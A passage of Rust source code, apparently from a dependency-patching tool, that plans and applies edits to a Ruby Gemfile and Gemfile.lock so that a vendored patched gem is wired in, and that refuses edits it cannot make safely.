    /// record then stays `Added` with the whole block, so revert still
    /// deletes the fence.
    RewireOurs {
        /// As [`GemfilePlan::Rewrite`]'s.
        line: usize,
        original_line: String,
        new_line: String,
        managed_block: Option<String>,
    },
    /// The gem is transitive (not declared): append a fenced managed block.
    Append { block: String },
}

/// The way out of a native-extension refusal (#2091): the modes that
/// compile the extension ("Ruby gems: native extensions" in
/// `docs/ecosystems.md`). Worded as hosted mode words its own refusals
/// ("patch <gem> with `--mode vendored` or `--mode agent`"): it names the
/// mode for this gem, not a whole-project command. `hosted` is false when
/// hosted mode would refuse the gem's declaration as well
/// ([`declaration_selects_source`]), and agent mode alone is named.
fn native_extensions_remedy(name: &str, hosted: bool) -> String {
    let modes = if hosted {
        "`--mode hosted` or `--mode agent`, which build"
    } else {
        "`--mode agent`, which builds"
    };
    format!("Patch {name} with {modes} the extension")
}

/// Whether a `gem "<name>"` declaration of the Gemfile `text` picks the
/// gem's source: it sits inside a `source` / `git` / `github` / `path`
/// block, or carries a source option, read by the shared
/// [`gemfile::source_option`] that hosted mode refuses with (so `gitlab:`
/// and custom `git_source` keys count too). Hosted mode refuses such a gem
/// (`redirect_gem_source_option`), so a remedy must not name it. Errs
/// towards `true`: a mode left out of a remedy costs less than one that
/// refuses.
fn declaration_selects_source(text: &str, name: &str) -> bool {
    let mut line_start = 0;
    for (line, is_code) in text.split('\n').zip(gem_call_lines(text)) {
        let start = line_start;
        line_start += line.len() + 1;
        if !is_code {
            continue;
        }
        let Some(decl) = gem_declaration(line.trim_start(), name) else {
            continue;
        };
        if crate::formats::gem::ruby::block_stack(text, start)
            .iter()
            .any(|frame| frame.source.is_some())
        {
            return true;
        }
        if gemfile::source_option(decl.rest).is_some() {
            return true;
        }
    }
    false
}

/// The way out of a platform-build refusal (#2091). Agent mode only: hosted
/// mode refuses a precompiled build as well
/// (`redirect_gem_platform_unsupported`).
fn platform_gem_remedy(name: &str) -> String {
    format!(
        "Patch {name} with `--mode agent`, which patches a precompiled gem where it is installed"
    )
}

/// The way out of an indented-declaration refusal (#2091), for the
/// declaration on the line that starts at byte `line_start` of `text`.
///
/// - Inside a `source` / `git` / `github` / `path` block, hosted mode
///   refuses the gem as well (`redirect_gem_source_option`), so agent mode
///   is the one named.
/// - Otherwise the top level is a way out, and so is hosted mode, which
///   edits a declaration where it is. When exactly one block is open and it
///   is a plain `group … do`, the `group:` option that replaces it is
///   spelled out ([`group_option`]). The takeover and eject of a hosted gem
///   raise this refusal too, so hosted mode is worded as the mode to leave
///   the gem to, which reads true whether or not it is hosted already.
fn indented_declaration_remedy(text: &str, line_start: usize, name: &str) -> String {
    let frames = crate::formats::gem::ruby::block_stack(text, line_start);
    if frames.iter().any(|frame| frame.source.is_some()) {
        return format!("patch {name} with `--mode agent`");
    }
    let top_level = match frames.as_slice() {
        [] => "write it without indentation".to_string(),
        [frame] if frame.line == frame.opener => {
            let header = text[frame.line..].lines().next().unwrap_or_default();
            match group_option(header) {
                Some(option) => format!("move it to the top level with the option `{option}`"),
                None => "move it to the top level".to_string(),
            }
        }
        _ => "move it to the top level".to_string(),
    };
    format!("{top_level}, or leave {name} to hosted mode (`--mode hosted`)")
}

/// The `group:` option that stands for the block `header` opens:
/// `group: :test` for `group :test do`, `group: [:development, :test]` for
/// `group :development, :test do`. `None` unless the line is a `group` call
/// whose arguments are all plain symbols: a `group` with options
/// (`optional: true`), a block parameter or a string name has no one-option
/// spelling that is sure to mean the same.
fn group_option(header: &str) -> Option<String> {
    let args = header
        .trim()
        .strip_prefix("group")?
        .strip_suffix("do")?
        .trim();
    let args = args
        .strip_prefix('(')
        .and_then(|a| a.strip_suffix(')'))
        .unwrap_or(args);
    let mut groups = Vec::new();
    for arg in args.split(',') {
        let arg = arg.trim();
        let mut chars = arg.strip_prefix(':')?.chars();
        let plain = chars
            .next()
            .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
            && chars.all(|c| c.is_ascii_alphanumeric() || c == '_');
        if !plain {
            return None;
        }
        groups.push(arg);
    }
    Some(match groups.as_slice() {
        [one] => format!("group: {one}"),
        many => format!("group: [{}]", many.join(", ")),
    })
}

/// Decide how to edit the Gemfile, or explain why it cannot be edited.
///
/// Deliberately conservative: only a single, top-level, statically-parseable
/// `gem "<name>" …` line qualifies for rewriting. Anything else — indented
/// (inside a `group`/`platforms`/conditional block), parenthesized,
/// continued onto the next line, conditional, or already carrying a
/// `path:`/`git:`/`github:` source — is refused rather than guessed at: a
/// wrong Gemfile rewrite executes on every `bundle` invocation. The one
/// `path:` exception is our own vendored dir for this gem (an older patch
/// uuid), which is repointed in place — see [`GemfilePlan::RewireOurs`].
fn plan_gemfile_edit(
    text: &str,
    name: &str,
    version: &str,
    rel: &str,
) -> Result<GemfilePlan, String> {
    let lines: Vec<&str> = text.split('\n').collect();
    // (line idx, top-level?, paren-call?, quote, rest-after-name)
    let mut found: Vec<(usize, bool, bool, char, String)> = Vec::new();
    let mut unparsed_mention = false;
    let code = gem_call_lines(text);
    for (i, line) in lines.iter().enumerate() {
        if !code[i] {
            continue;
        }
        let trimmed = line.trim_start();
        if let Some(d) = gem_declaration(trimmed, name) {
            found.push((
                i,
                trimmed.len() == line.len(),
                d.paren,
                d.quote,
                d.rest.to_string(),
            ));
        } else if gem_call_mentions_name(trimmed, name) {
            unparsed_mention = true;
        }
    }
    if found.is_empty() {
        // Gate the append behind the looser "declared at all?" probe (the
        // redirect rewriter's `declared_re` twin): a declaration the strict
        // grammar above cannot see — `gem"{name}"` with no separator,
        // `gem ("{name}")` with a space before the paren, both valid Ruby —
        // must refuse, never Append. Appending the managed block next to the
        // unseen declaration leaves the Gemfile declaring the gem TWICE, and
        // bundler hard-fails every install on the duplicate.
        if unparsed_mention {
            return Err(format!(
                "a `gem` call names \"{name}\" in a form the line grammar cannot parse; \
                 refusing to append a second declaration (bundler hard-fails on duplicates)"
            ));
        }
        // The block goes at the end of the file, and is a declaration only
        // if Ruby runs what stands there (#2582).
        if GemfileLines::of(text).ends_in_data {
            return Err(format!(
                "the Gemfile ends in an `__END__` data section, which Ruby does not run, so a \
                 declaration of \"{name}\" appended to it would not be read; patch {name} \
                 with `--mode agent`"
            ));
        }
        // The block takes the file's line endings: an LF block in a CRLF
        // Gemfile leaves it mixed (#1821). Its declaration is one the
        // Gemfile did not have, so it is `require: false`: without the
        // option `Bundler.require` starts loading the gem at boot (#2084).
        let nl = line_endings::terminator(text);
        return Ok(GemfilePlan::Append {
            block: format!(
                "{MANAGED_OPEN}{nl}gem \"{name}\", \"{version}\", path: \"{rel}\"{REQUIRE_FALSE}{nl}{MANAGED_CLOSE}{nl}"
            ),
        });
    }
    if found.len() > 1 {
        return Err(format!(
            "`gem \"{name}\"` is declared more than once in the Gemfile"
        ));
    }
    let (idx, top_level, paren, q, rest) = found.remove(0);
    // The CR of a CRLF line is its ending, not part of the declaration: the
    // rewritten line puts it back at its end (#1821).
    let cr = if lines[idx].ends_with('\r') { "\r" } else { "" };
    let rest = rest.strip_suffix('\r').unwrap_or(&rest);
    if !top_level {
        let line_start: usize = lines[..idx].iter().map(|line| line.len() + 1).sum();
        let remedy = indented_declaration_remedy(text, line_start, name);
        return Err(format!(
            "the `gem \"{name}\"` declaration is indented (inside a group/conditional block); \
             {remedy}"
        ));
    }
    if paren {
        return Err(format!(
            "the `gem \"{name}\"` declaration uses a parenthesized call"
        ));
    }
    // Our own wiring from an older patch uuid: the `path:` value parses as
    // the socket vendor dir for exactly this gem. Repoint it in place —
    // refusing here (the source-option blocklist below) would make every
    // patch update demand a manual `vendor --revert` first. A path that
    // parses as anything else (a user fork, another gem's dir) still refuses.
    if let Some(prev_rel) = gem_line_path_value(rest) {
        if is_our_vendor_rel(prev_rel, name, version) {
            let original_line = lines[idx].to_string();
            // The fence lines are matched and recorded with their own
            // endings, so the record is the block as it stands in the file.
            let fence = |i: usize, want: &str| {
                lines
                    .get(i)
                    .is_some_and(|l| l.strip_suffix('\r').unwrap_or(l) == want)
            };
            // The closing fence stands below the declaration's last line:
            // its one line, or the last of the lines a formatter wrapped it
            // over (#2903).
            let last = statement_from(text, idx, lines[idx]).map_or(idx, |s| *s.lines.end());
            let in_block =
                idx > 0 && fence(idx - 1, MANAGED_OPEN) && fence(last + 1, MANAGED_CLOSE);
            // The rel appears exactly once (its charset excludes quotes and
            // `#`, and the code before `path:` cannot contain a `/`-bearing
            // token); swapping just the value preserves quote style and
            // trailing options verbatim.
            let body = original_line.strip_suffix('\r').unwrap_or(&original_line);
            let mut new_line = body.replacen(prev_rel, rel, 1);
            // A block line that ends at its `path:` value is the one
            // releases up to 5.1 appended: it gains the `require: false`
            // the block is now written with (#2084). A line with anything
            // after that value (an option, a comment, a modifier, a `;`)
            // was edited by hand and keeps its bytes: text added behind it
            // could land outside the call's arguments. So does a
            // declaration outside the block, which the Gemfile had before
            // the patch.
            let ends_at_path = rest
                .strip_suffix(['"', '\''])
                .is_some_and(|code| code.ends_with(prev_rel));
            if in_block && ends_at_path && keywords_after_path(rest).is_empty() {
                new_line.push_str(REQUIRE_FALSE);
            }
            new_line.push_str(cr);
            let managed_block = in_block.then(|| {
                let mut block = format!("{}\n{new_line}\n", lines[idx - 1]);
                for line in &lines[idx + 1..=last + 1] {
                    block.push_str(line);
                    block.push('\n');
                }
                block
            });
            return Ok(GemfilePlan::RewireOurs {
                line: idx,
                original_line,
                new_line,
                managed_block,
            });
        }
    }
    if let Some(reason) = rest_blocks_edit(rest) {
        return Err(format!(
            "the `gem \"{name}\"` declaration is not editable: {reason}"
        ));
    }
    // Trailing options (`require: false`, `group: :test`, …) must survive the
    // rewrite: dropping `require: false` auto-requires the gem at boot,
    // changing app behavior while vendored.
    // Positional arguments the tail keeps (`gem "x", *V`, `gem "x",
    // VERSION`, `ENV.fetch(…)`) are version constraints, superseded by the
    // exact pin exactly like quoted ones: carried after `path:` they are a
    // Ruby syntax error, and carried before it bundler sees `(= v, ~> 1)`
    // against the lock's `(= v)!` and refuses every frozen install (#847).
    let opts = gemfile::trailing_options(rest);
    let tail = split_kept_tail(&opts);
    let mut new_line = format!("gem {q}{name}{q}, {q}{version}{q}, path: {q}{rel}{q}");
    if !tail.keywords.is_empty() {
        new_line.push_str(", ");
        new_line.push_str(tail.keywords);
    }
    if !tail.comment.is_empty() {
        new_line.push(' ');
        new_line.push_str(tail.comment);
    }
    new_line.push_str(cr);
    Ok(GemfilePlan::Rewrite {
        line: idx,
        original_line: lines[idx].to_string(),
        new_line,
    })
}

/// [`plan_gemfile_edit`] with the refusals that read the lock:
/// [`options_hash_refusal`] and [`refuse_append_of_direct_dependency`].
fn plan_gemfile_wiring(
    gemfile_text: &str,
    lock_text: &str,
    name: &str,
    version: &str,
    rel: &str,
) -> Result<GemfilePlan, String> {
    let plan = plan_gemfile_edit(gemfile_text, name, version, rel)?;
    if let GemfilePlan::Rewrite { line, .. } = plan {
        if let Some(detail) = options_hash_refusal(gemfile_text, lock_text, name, line) {
            return Err(detail);
        }
    }
    refuse_append_of_direct_dependency(plan, gemfile_text, lock_text, name)
}

/// Why the in-place rewrite of the `gem "<name>"` declaration would drop
/// its options (#2518); `None` when it drops version requirements only.
///
/// The rewrite keeps the arguments written as options (`key: v`,
/// `key => v`, `**opts`) and drops every other one as a version
/// requirement the exact pin supersedes ([`split_kept_tail`]). Bundler
/// takes a trailing Hash as the call's options, so two last arguments are
/// not requirements:
///
/// - a `{ … }` hash literal;
/// - a constant, a local variable or a lookup that the lock does not show
///   to be a requirement ([`Declaration::unaccounted_last`], the rule
///   hosted mode refuses the same declaration by).
///
/// Dropped, `require: false` would load the gem at boot, `group:` would
/// move it to the default group and `platforms:` would make it a
/// dependency where it was none, all behind a `success`. Hosted mode
/// refuses both shapes too, so the way out names agent mode alone.
///
/// `line` is the index of the line the plan rewrites
/// ([`GemfilePlan::Rewrite`]). The plan and the declaration reader each
/// decide which lines are code, and they can disagree about what stands
/// above that line (#2614), so the line is always among the calls checked:
/// where the reader lists no call on it, the line is read on its own, and
/// a line that cannot be read that way either is refused.
///
/// Not covered: a hash inside a splatted array (`ARGS = ["~> 3.1",
/// { require: false }]`, `gem "rack", *ARGS`). A last `*splat` is dropped
/// as requirements, as before (#847).
///
/// [`Declaration::unaccounted_last`]: declarations::Declaration::unaccounted_last
fn options_hash_refusal(
    gemfile_text: &str,
    lock_text: &str,
    name: &str,
    line: usize,
) -> Option<String> {
    use declarations::ArgKind;
    let lock = crate::formats::gem::parse(lock_text);
    let entry = lock
        .dependencies
        .as_ref()
        .and_then(|deps| deps.entries.iter().find(|entry| entry.name == name))
        .and_then(|entry| lock_text.split('\n').nth(entry.line_no - 1))
        .map_or("", str::trim);
    let gemspec = crate::formats::gem::gemspec::gemspec_directives(gemfile_text)
        .map_or(true, |directives| !directives.is_empty());
    // The plan rewrites the one declaration the line grammar reads. Every
    // call the reader lists for the gem is checked, so that which of them
    // the grammar took never decides whether options are dropped.
    let decls = declarations::declarations(gemfile_text);
    let mut read: Vec<(&declarations::Declaration, &str)> =
        decls.of(name).map(|decl| (decl, gemfile_text)).collect();
    // The line the plan rewrites, when the reader lists no call on it.
    let line_start: usize = gemfile_text
        .split('\n')
        .take(line)
        .map(|above| above.len() + 1)
        .sum();
    let line_text = gemfile_text.split('\n').nth(line).unwrap_or_default();
    let line_text = line_text.strip_suffix('\r').unwrap_or(line_text);
    let on_line = line_start..=line_start + line_text.len();
    let alone;
    if !read.iter().any(|(decl, _)| on_line.contains(&decl.start)) {
        alone = declarations::declarations(line_text);
        let listed = read.len();
        read.extend(alone.of(name).map(|decl| (decl, line_text)));
        if read.len() == listed {
            return Some(format!(
                "the `gem \"{name}\"` declaration is not editable: its arguments cannot be \
                 read, so the rewrite could drop its options; write it as one `gem \"{name}\"` \
                 line with its options as literal `key: value` arguments, or patch {name} with \
                 `--mode agent`"
            ));
        }
    }
    let (why, literal) = read.into_iter().find_map(|(decl, text)| {
        let last = decl.args.last()?;
        let arg = &text[last.start..last.end];
        if last.kind == ArgKind::Dynamic && arg.starts_with('{') {
            return Some((
                format!(
                    "its last argument `{arg}` is a hash, which bundler reads as its options \
                     and the rewrite would drop"
                ),
                "spell its options out as literal `key: value` arguments",
            ));
        }
        let opaque = decl.unaccounted_last_given(text, entry, gemspec)?;
        // Why the lock's entry does not settle what the argument is.
        let unsettled = if decl.args.iter().any(|arg| arg.kind == ArgKind::Dynamic) {
            "a splat before it hides how many version requirements the call has"
        } else if gemspec {
            "the Gemfile's `gemspec` directive can add requirements to the entry \
             Gemfile.lock has for the gem"
        } else {
            "Gemfile.lock does not show one version requirement for each positional argument"
        };
        Some((
            format!(
                "its last argument `{opaque}` is not a literal and may be an options hash, \
                 which the rewrite would drop ({unsettled})"
            ),
            "write it as a literal (a version requirement as a string, options as literal \
             `key: value` arguments)",
        ))
    })?;
    Some(format!(
        "the `gem \"{name}\"` declaration is not editable: {why}; {literal}, or patch {name} \
         with `--mode agent`"
    ))
}

/// Refuse an [`GemfilePlan::Append`] for a gem the lock lists under
/// `DEPENDENCIES`: bundler resolved it as a DIRECT dependency, so the Gemfile
/// declares it somewhere the line grammar cannot see (`eval_gemfile`, a
/// loop, a gemspec). The managed block would declare it a second time and
/// bundler refuses every install (#482). Every other plan passes through.
/// `gemfile_text` is the Gemfile the plan was made for; the refusal reads
/// it to word its way out ([`out_of_sight_declaration_remedy`]).
fn refuse_append_of_direct_dependency(
    plan: GemfilePlan,
    gemfile_text: &str,
    lock_text: &str,
    name: &str,
) -> Result<GemfilePlan, String> {
    if matches!(plan, GemfilePlan::Append { .. })
        && crate::formats::gem::lock_lists_direct_dependency(lock_text, name)
    {
        return Err(format!(
            "Gemfile.lock lists \"{name}\" as a direct dependency, but the Gemfile declares \
             it somewhere the line grammar cannot edit (an `eval_gemfile`d file, a loop, a \
             gemspec); refusing to append a second declaration (bundler hard-fails on \
             duplicates); {}",
            out_of_sight_declaration_remedy(gemfile_text, name)
        ));
    }
    Ok(plan)
}

/// The way out of [`refuse_append_of_direct_dependency`] (#2151): a `gem`
/// line the line grammar can edit, or agent mode. Hosted mode is not named:
/// it refuses a gem declared in a gemspec, an `eval_gemfile`d file or a
/// loop for the same reason (`redirect_gem_declaration_not_visible`).
///
/// The line stands in place of a `gem` call that declares the gem out of
/// sight, never next to it: the rewrite gives the line an exact version
/// and a `path:`, and bundler refuses a Gemfile whose two declarations of
/// a gem differ. A gemspec's development dependency is no `gem` call and
/// stays.
///
/// Where the Gemfile has a `gemspec` directive, the line goes above it: a
/// gemspec development dependency on the gem merged into a line below the
/// directive is refused next ([`gemspec_merge_refusal`]). A Gemfile whose
/// directives cannot be read gets no such hint: what could not be read
/// may be no directive at all (a variable named `gemspec`).
fn out_of_sight_declaration_remedy(gemfile_text: &str, name: &str) -> String {
    let above_gemspec = crate::formats::gem::gemspec::gemspec_directives(gemfile_text)
        .is_ok_and(|directives| !directives.is_empty());
    let place = if above_gemspec {
        " above `gemspec`"
    } else {
        ""
    };
    format!(
        "declare it with one literal `gem \"{name}\"` line{place} in the Gemfile, in place \
         of any other `gem` call that declares it, or patch {name} with `--mode agent`"
    )
}

/// Looser "declared at all?" probe — the redirect rewriter's `declared_re`
/// twin. True when a non-comment line is a `gem` call (the keyword followed
/// by anything but an identifier character) whose arguments quote the exact
/// gem name, in ANY form — including ones [`gem_declaration`]'s strict
/// grammar cannot see. Gates [`plan_gemfile_edit`]'s transitive Append plan
/// fail-closed; a false positive (the name quoted elsewhere in a `gem` call's
/// arguments) costs an honest refusal, never a wrong edit.
fn gem_call_mentions_name(trimmed: &str, name: &str) -> bool {
    let Some(rest) = trimmed.strip_prefix("gem") else {
        return false;
    };
    if rest
        .chars()
        .next()
        .is_some_and(|c| c.is_ascii_alphanumeric() || c == '_')
    {
        return false;
    }
    rest.contains(&format!("\"{name}\"")) || rest.contains(&format!("'{name}'"))
}

/// Which lines of a Gemfile are text and which open with a `gem` call,
/// one answer per line of the file split at `\n`. Every reader here that
/// looks for a `gem` call line by line asks this first, so that the plan,
/// the edit and the revert agree on which lines declare a gem (#2582).
///
/// The lines come from [`code_lines`], the reader the gemspec merge check
/// finds the declaration with ([`gemspec_merge_refusal`]), so the two
/// cannot pick different lines. It reads each line on its own and carries
/// no string over a line break: a `gem` line inside a string that spans
/// lines still counts as code here, where one stray quote the reader took
/// for an open string would hide every declaration below it.
///
/// A heredoc or `=begin` block that runs to the end of the file is not
/// believed. Ruby does not load such a file, so the bundler that wrote
/// the lock read something else there: a `<<` that opens no heredoc
/// (`list <<item`, one inside a `%w[…]` or a regexp). Those lines are
/// read as before #2582, each one code unless it is a `#` comment, so a
/// declaration below them is still seen.
///
/// [`code_lines`]: crate::formats::gem::manifest::code_lines
struct GemfileLines {
    /// The line is inside a `=begin` … `=end` block, a heredoc body or
    /// the `__END__` section.
    is_text: Vec<bool>,
    /// The line opens with the word `gem`, in code.
    is_gem_call: Vec<bool>,
    /// A line appended to the file would be in its `__END__` section.
    ends_in_data: bool,
}

impl GemfileLines {
    fn of(text: &str) -> Self {
        // One line more than the file has: whether the reader takes it
        // for code says how the file ends.
        const END: &str = "socket-patch: end of file";
        let last_line = if text.is_empty() || text.ends_with('\n') {
            ""
        } else {
            "\n"
        };
        let probe = format!("{text}{last_line}{END}");
        let lines: Vec<&str> = probe.split('\n').collect();
        let end = lines.len() - 1;
        let mut is_text = vec![true; lines.len()];
        let mut is_gem_call = vec![false; lines.len()];
        for (i, _, code) in crate::formats::gem::manifest::code_lines(&probe) {
            is_text[i] = false;
            is_gem_call[i] = code.trim_start().starts_with("gem");
        }
        let mut ends_in_data = false;
        if is_text[end] {
            let start = is_text.iter().rposition(|text| !text).map_or(0, |i| i + 1);
            ends_in_data = lines[start].trim_end() == "__END__";
            if !ends_in_data {
                for i in start..=end {
                    is_text[i] = false;
                    is_gem_call[i] = lines[i].trim_start().starts_with("gem");
                }
            }
        }
        // The answers for the file's own lines. Its last piece is empty
        // when it ends in a line break, and stands where the probe is.
        let own = text.split('\n').count();
        is_text.truncate(own);
        is_gem_call.truncate(own);
        if own == lines.len() {
            is_text[end] = false;
            is_gem_call[end] = false;
        }
        GemfileLines {
            is_text,
            is_gem_call,
            ends_in_data,
        }
    }
}

/// [`GemfileLines::is_text`] of the Gemfile `text`.
fn text_lines(text: &str) -> Vec<bool> {
    GemfileLines::of(text).is_text
}

/// [`GemfileLines::is_gem_call`] of the Gemfile `text`.
fn gem_call_lines(text: &str) -> Vec<bool> {
    GemfileLines::of(text).is_gem_call
}

/// A leading Ruby string literal `"…"` / `'…'` (no escape handling):
/// `(quote, contents, the text after the closing quote)`.
pub(crate) fn quoted_literal(s: &str) -> Option<(char, &str, &str)> {
    let q = s.chars().next().filter(|c| *c == '"' || *c == '\'')?;
    let rest = &s[1..];
    let end = rest.find(q)?;
    Some((q, &rest[..end], &rest[end + 1..]))
}

/// One `gem "<name>"` / `gem '<name>'` declaration (see [`gem_declaration_any`]).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct GemDecl<'a> {
    pub(crate) name: &'a str,
    pub(crate) quote: char,
    /// Everything after the name's closing quote.
    pub(crate) rest: &'a str,
    /// Whether the call is parenthesized (`gem("x"…`).
    pub(crate) paren: bool,
}

/// Match `gem "<name>"` / `gem '<name>'` (or the parenthesized call form) at
/// the start of a trimmed line, for any gem name. Space OR tab after the
/// keyword — a tab-separated declaration the grammar cannot see would fall
/// through to the transitive Append plan, leaving the Gemfile declaring the
/// gem twice (bundler hard-fails on the duplicate). Never `gemspec` /
/// `gem_group`. Shared with lockfile discovery's Gemfile `source … do` block
/// reader (`vex::discover::gem`).
pub(crate) fn gem_declaration_any(trimmed: &str) -> Option<GemDecl<'_>> {
    let rest = trimmed.strip_prefix("gem")?;
    let (paren, rest) = match rest.strip_prefix([' ', '\t']) {
        Some(r) => (false, r),
        None => (true, rest.strip_prefix('(')?),
    };
    let (quote, name, rest) = quoted_literal(rest.trim_start())?;
    Some(GemDecl {
        name,
        quote,
        rest,
        paren,
    })
}

/// [`gem_declaration_any`] for exactly the gem `name`.
fn gem_declaration<'a>(trimmed: &'a str, name: &str) -> Option<GemDecl<'a>> {
    gem_declaration_any(trimmed).filter(|d| d.name == name)
}

/// The parts of a gem declaration's kept argument tail (what
/// [`gemfile::trailing_options`] returns) that survive the vendored
/// rewrite: the keyword options after any leading positional arguments,
/// and a trailing `#` comment. Each is a verbatim slice, trimmed.
struct KeptTail<'a> {
    keywords: &'a str,
    comment: &'a str,
}

/// Split the kept tail at the first keyword argument: a `key:` label, a
/// `"key":` label, a `=>` pair or a `**` double splat. Everything before it
/// (`*V`, `VERSION`, `ENV.fetch("V", "~> 1")`, a later quoted constraint) is
/// positional and dropped. Commas, `=>` and `#` only count outside strings
/// and brackets.
fn split_kept_tail(opts: &str) -> KeptTail<'_> {
    let bytes = opts.as_bytes();
    let mut quote: Option<u8> = None;
    let mut depth: i64 = 0;
    let mut arg_start = 0;
    let mut code_end = opts.len();
    let mut keyword_start: Option<usize> = None;
    let mut rocket = false;
    let mut i = 0;
    let close_arg = |start: usize, end: usize, rocket: bool, kw: &mut Option<usize>| {
        if kw.is_none() && (rocket || is_keyword_arg(opts[start..end].trim())) {
            *kw = Some(start);
        }
    };
    while i < bytes.len() {
        let c = bytes[i];
        if let Some(q) = quote {
            if c == b'\\' {
                i += 1;
            } else if c == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        match c {
            b'"' | b'\'' => quote = Some(c),
            b'(' | b'[' | b'{' => depth += 1,
            b')' | b']' | b'}' => depth -= 1,
            b'=' if depth == 0 && bytes.get(i + 1) == Some(&b'>') => rocket = true,
            b',' if depth == 0 => {
                close_arg(arg_start, i, rocket, &mut keyword_start);
                arg_start = i + 1;
                rocket = false;
            }
            b'#' if depth == 0 => {
                code_end = i;
                break;
            }
            _ => {}
        }
        i += 1;
    }
    close_arg(arg_start, code_end, rocket, &mut keyword_start);
    let code = &opts[..code_end];
    let comment = opts[code_end..].trim();
    match keyword_start {
        Some(k) => KeptTail {
            keywords: code[k..].trim(),
            comment,
        },
        None => KeptTail {
            keywords: "",
            comment,
        },
    }
}

/// True when one top-level argument is a keyword argument: a `**` double
/// splat or a `key:` / `"key":` label (not a `Const::Path`).
fn is_keyword_arg(arg: &str) -> bool {
    if arg.starts_with("**") {
        return true;
    }
    let label_end = match arg.as_bytes().first() {
        Some(q @ (b'"' | b'\'')) => arg[1..].find(*q as char).map(|e| e + 2),
        Some(b) if b.is_ascii_alphabetic() || *b == b'_' => Some(
            arg.find(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
                .map(|e| match arg.as_bytes()[e] {
                    b'?' | b'!' => e + 1,
                    _ => e,
                })
                .unwrap_or(arg.len()),
        ),
        _ => None,
    };
    let Some(end) = label_end else {
        return false;
    };
    let after = &arg.as_bytes()[end..];
    after.first() == Some(&b':') && after.get(1) != Some(&b':')
}

/// Why the text after the gem name blocks an in-place rewrite (`None` = safe).
/// Only the code before any `#` comment counts — a comment trailing plain
/// version constraints is dropped by the rewrite (acceptable: the verbatim
/// original line lives in the ledger for revert), while one trailing kept
/// options rides along with them verbatim. Every source-selecting option is
/// blocked, not just `path:`/`git:`: bundler allows ONE source per gem, so a
/// preserved `source:`, `gitlab:` or custom `git_source` key (in any
/// spelling — the shared [`gemfile::source_option`] reader, the one hosted
/// mode refuses with) alongside the `path:` we add would fail every
/// `bundle` invocation. And so is a computed positional argument
/// ([`gemfile::inert_positionals`]): the rewrite drops the positional
/// arguments and `vendor --revert` puts the declaration back from the
/// committed ledger, which it does only for arguments that evaluate
/// nothing — so the same test decides what the revert restores
/// ([`OwnGem::rewrite_refusal`]).
fn rest_blocks_edit(rest: &str) -> Option<String> {
    if let Some(reason) = gem_line_tail_blocks_edit(rest) {
        return Some(reason);
    }
    let code = rest.split('#').next().unwrap_or("").trim();
    if code.is_empty() {
        return None;
    }
    if !gemfile::inert_positionals(rest) {
        return Some(
            "it computes a positional argument (a method call, a string interpolating one, or a \
             hash naming a source), which `vendor --revert` could not put back safely; use a \
             literal, a constant or an ENV lookup"
                .to_string(),
        );
    }
    // A `**opts` splat is kept after `path:` (#847): a source hidden in it
    // makes bundler refuse the Gemfile loudly. (A trailing hash literal is
    // refused by [`options_hash_refusal`].)
    gemfile::source_option(rest)
        .filter(|opt| !opt.dynamic)
        .map(|opt| {
            format!(
                "the declaration already carries `{}` (revert any previous vendoring first)",
                opt.spelling
            )
        })
}

/// The quoted `path:` option value on a gem line's argument tail (only the
/// code before any `#` comment counts) — the form our own rewrite emits.
/// `None` for anything else (`:path =>`, interpolation, no `path:` at all):
/// those fall through to [`rest_blocks_edit`]'s refusal, fail-closed.
fn gem_line_path_value(rest: &str) -> Option<&str> {
    let code = rest.split('#').next().unwrap_or("");
    let idx = code.find("path:")?;
    if idx > 0 && !matches!(code.as_bytes()[idx - 1], b' ' | b'\t' | b',') {
        return None;
    }
    let after = code[idx + "path:".len()..].trim_start();
    let q = after.chars().next()?;
    if q != '"' && q != '\'' {
        return None;
    }
    let value = &after[1..];
    let end = value.find(q)?;
    Some(&value[..end])
}

/// True when a `path:`/`remote:` value is OUR vendored dir for exactly this
/// gem (`.socket/vendor/gem/<any-uuid>/<name>-<version>`) — the shape
/// [`vendor_gem`] wires, and the only wiring a patch UPDATE (new uuid, same
/// purl) may rewire.
fn is_our_vendor_rel(value: &str, name: &str, version: &str) -> bool {
    parse_vendor_path(value)
        .is_some_and(|p| p.eco == "gem" && p.leaf == format!("{name}-{version}"))
}

fn apply_gemfile_plan(text: &str, plan: &GemfilePlan) -> String {
    match plan {
        GemfilePlan::Rewrite {
            line,
            original_line,
            new_line,
        }
        | GemfilePlan::RewireOurs {
            line,
            original_line,
            new_line,
            ..
        } => {
            // The line the plan chose, not the first one that reads the
            // same: that may be text above the declaration (#2582).
            let mut lines: Vec<&str> = text.split('\n').collect();
            if let Some(slot) = lines.get_mut(*line).filter(|l| **l == original_line) {
                *slot = new_line;
            }
            lines.join("\n")
        }
        GemfilePlan::Append { block } => {
            let mut out = text.to_string();
            if !out.is_empty() && !out.ends_with('\n') {
                out.push_str(line_endings::terminator(text));
            }
            out.push_str(block);
            out
        }
    }
}

// ── Gemfile.lock editing ─────────────────────────────────────────────────────

/// The applied lock edit plus the verbatim fragments the ledger records.
struct LockEdit {
    text: String,
    /// The gem's GEM spec block as removed (4-space line + 6-space sublines);
    /// for a gem locked as platform gems, every platform's block in lock
    /// order.
    removed_spec_block: Vec<String>,
    /// The platform of each removed block, in lock order; empty when the
    /// one block is the plain `name (version)` entry.
    platforms: Vec<String>,
    /// The pre-vendor DEPENDENCIES entry (`None` = the gem was transitive and
    /// the entry was added; revert deletes it).
    old_dep_line: Option<String>,
    /// The emitted PATH section lines.
    path_section: Vec<String>,
    /// The DEPENDENCIES entry we wrote (`  <name> (= <version>)!`).
    new_dep_line: String,
    /// CHECKSUMS rewrites `(original line, bare replacement)`, one per
    /// removed block that had a registry line; empty when the lock has no
    /// CHECKSUMS section, no entry for the gem, or every entry was already
    /// bare (idempotency: our own edit is never recorded as an "original" —
    /// reverting it onto a registry-sourced lock would break frozen
    /// installs).
    checksum_rewrites: Vec<(String, String)>,
    /// The spec block was lifted from OUR OWN previous PATH section (a
    /// re-vendor to a newer patch uuid), not from GEM/specs: the lifted
    /// fragments are this backend's own prior wiring, so the caller records
    /// `original: None` and the true pre-vendor originals ride forward from
    /// the ledger entry being replaced (`persist_vendor_entry`).
    rewired_ours: bool,
    /// The already-bare CHECKSUMS lines of the gem's removed blocks.
    /// Only consulted on a re-vendor (`rewired_ours`): the checksum record
    /// must ride again or the first run's registry `sha256=` restore lines
    /// drop out of the ledger with the entry being replaced.
    checksum_bare: Vec<String>,
